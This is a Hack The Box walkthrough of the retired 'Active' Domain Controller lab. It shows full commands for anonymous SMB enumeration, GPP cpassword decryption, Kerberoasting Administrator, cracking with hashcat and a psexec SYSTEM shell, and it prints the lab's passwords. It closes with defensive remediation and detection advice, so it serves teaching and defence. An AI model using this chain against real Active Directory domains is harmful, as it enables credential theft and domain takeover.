---
title: "Active — Hack The Box AD Walkthrough"
description: "Complete Active Directory walkthrough of HTB Active: anonymous SMB enumeration of the Replication share, decrypting legacy GPP Groups.xml credentials, Kerberoasting the Administrator SPN, and achieving SYSTEM access via psexec."
pubDate: 2026-07-21
platform: "Hack The Box"
os: "Windows"
difficulty: "Easy"
category: "Active Directory"
order: 2
tags: ["htb", "active-directory", "gpp", "kerberoasting", "smb", "psexec"]
---

## 1. Introduction

**Active** is one of the cleanest foundational Active Directory boxes for understanding two real-world enterprise misconfigurations that still appear in internal assessments: **legacy Group Policy Preferences (GPP) credentials** exposed on readable SMB shares, and **Kerberoasting against a privileged account with an SPN**.

The main lesson from this box is simple: you do not need an exotic exploit to compromise a Domain Controller when authentication hygiene breaks down. One unauthenticated share exposes a service account, and one SPN attached to `Administrator` turns a low-privileged domain user into full Domain Admin.

---

## 2. Complete Attack Chain

```text
Unauthenticated Attacker
          |
          v
  SMB Null Session (:445)
   Replication Share (READ)
          |
          v
  Groups.xml (GPP cpassword)
   gpp-decrypt -> svc_tgs
          |
          v
  Kerberoasting (GetUserSPNs.py)
   SPN on Administrator
          |
          v
  Hashcat Mode 13100 (TGS-REP)
   Cleartext Admin Password
          |
          v
  impacket-psexec -> SYSTEM / DA
```

---

## 3. Reconnaissance

Start with a full TCP port scan and targeted service/script enumeration:

```bash
sudo nmap -sC -sV -p- --min-rate 1500 <TARGET_IP> -oA nmap/active
```

Key open ports:

```text
53/tcp    open  domain        Microsoft DNS 6.1.7601 (Windows Server 2008 R2 SP1)
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows AD LDAP (Domain: active.htb)
445/tcp   open  microsoft-ds  SMB (Message signing enabled and required)
464/tcp   open  kpasswd5
3268/tcp  open  ldap          Global Catalog
```

Whenever you see **53 (DNS), 88 (Kerberos), 389 (LDAP), and 445 (SMB)** together, you are looking at a **Domain Controller**. Immediately add the domain and hostname to `/etc/hosts`—Kerberos requires hostnames rather than raw IPs:

```bash
echo "<TARGET_IP> active.htb dc.active.htb" | sudo tee -a /etc/hosts
```

---

## 4. SMB Enumeration & GPP Credential Discovery

Before brute-forcing anything, check for anonymous (null-session) SMB access:

```bash
smbclient -L //<TARGET_IP> -N
```

This returns standard shares plus a non-default share named **`Replication`**:

```text
Sharename       Type      Comment
---------       ----      -------
ADMIN$          Disk      Remote Admin
C$              Disk      Default share
IPC$            IPC       Remote IPC
NETLOGON        Disk      Logon server share
Replication     Disk
SYSVOL          Disk      Logon server share
Users           Disk
```

Verify effective permissions with `smbmap`:

```bash
smbmap -H <TARGET_IP>
```

`Replication` allows **READ ONLY** anonymous access. Recursively listing its contents reveals a familiar Group Policy hierarchy—including **`Groups.xml`**:

```bash
smbmap -H <TARGET_IP> -r Replication/active.htb --depth 5 -A Groups.xml -q
```

Or interactively with `smbclient`:

```bash
smbclient //<TARGET_IP>/Replication -N -c 'recurse ON; prompt OFF; mget *'
```

Inspecting `active.htb/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Preferences/Groups/Groups.xml` reveals a `cpassword` attribute for **`active.htb\SVC_TGS`**:

```xml
<User name="active.htb\SVC_TGS" ...>
  <Properties cpassword="edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ"
              userName="active.htb\SVC_TGS" />
</User>
```

### Why `cpassword` Is Completely Broken

Years ago, Microsoft encrypted Group Policy Preference passwords with AES-256—**but publicly published the exact 32-byte AES key on MSDN**. Anyone who can read `Groups.xml` can decrypt it instantaneously:

```bash
gpp-decrypt edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ
```

Decrypted credentials:

```text
active.htb\svc_tgs : GPPstillStandingStrong2k18
```

---

## 5. Authenticated Enumeration as `svc_tgs`

With valid domain credentials, re-check SMB shares and enumerate domain users:

```bash
nxc smb <TARGET_IP> -u svc_tgs -p 'GPPstillStandingStrong2k18' --shares
impacket-GetADUsers -all active.htb/svc_tgs:'GPPstillStandingStrong2k18' -dc-ip <TARGET_IP>
```

`svc_tgs` now has `READ ONLY` access to `NETLOGON`, `SYSVOL`, `Replication`, and **`Users`**—which gives access to `user.txt` inside `Users\SVC_TGS\Desktop\user.txt`:

```bash
smbclient //<TARGET_IP>/Users -U 'active.htb\svc_tgs%GPPstillStandingStrong2k18' \
  -c 'get SVC_TGS/Desktop/user.txt'
```

---

## 6. Privilege Escalation: Kerberoasting `Administrator`

Because we hold a valid domain user account (`svc_tgs`), we can query Active Directory for accounts that have a **Service Principal Name (SPN)** configured.

Why does this matter? Any authenticated domain user can ask the KDC for a **TGS service ticket** for any SPN—and the KDC encrypts that ticket with the **service account's own password hash**. We can then crack that ticket offline with zero further interaction with the Domain Controller.

Run Impacket's `GetUserSPNs.py`:

```bash
impacket-GetUserSPNs active.htb/svc_tgs:'GPPstillStandingStrong2k18' \
  -dc-ip <TARGET_IP> -request -outputfile admin_tgs.hash
```

The query shows that **`Administrator`** itself has an SPN (`active/CIFS:445`) attached to it! It immediately dumps a Kerberos 5 TGS-REP hash (`etype 23` / RC4, Hashcat mode `13100`).

Crack the ticket offline:

```bash
hashcat -m 13100 admin_tgs.hash /usr/share/wordlists/rockyou.txt -O
```

Recovered credentials:

```text
active.htb\Administrator : <CRACKED_ADMIN_PASSWORD>
```

*(On the retired HTB Active lab, this resolves via `rockyou.txt` to the classic Administrator password `Ticketmaster1968`.)*

---

## 7. Domain Admin Access via `psexec`

With cleartext Domain Administrator credentials and TCP `445` open, spawn a `SYSTEM` shell on the Domain Controller:

```bash
impacket-psexec active.htb/Administrator:'Ticketmaster1968'@<TARGET_IP>
```

Inside the shell (`C:\Windows\system32>`), read `root.txt` from `C:\Users\Administrator\Desktop\root.txt`.

---

## 8. Key Takeaways & Defensive Remediation

1. **Remove Legacy GPP Passwords**: Audit `SYSVOL` and `Replication` shares for any `Groups.xml`, `Services.xml`, `ScheduledTasks.xml`, or `Drives.xml` containing `cpassword`. Use **gMSA** or **LAPS** instead.
2. **Restrict Anonymous SMB Access**: Disable null/guest access to non-public shares and require authentication + least privilege on `Replication`.
3. **Never Assign SPNs to High-Privilege Users**: Human admin accounts (`Administrator`, Domain Admins) must never carry SPNs. Use dedicated gMSAs with 25+ character auto-rotated passwords for services.
4. **Monitor for Kerberoasting**: Alert on **Windows Event ID 4769** with `Ticket Encryption Type: 0x17` (RC4) requested for privileged accounts or high-volume SPN requests from a single host.
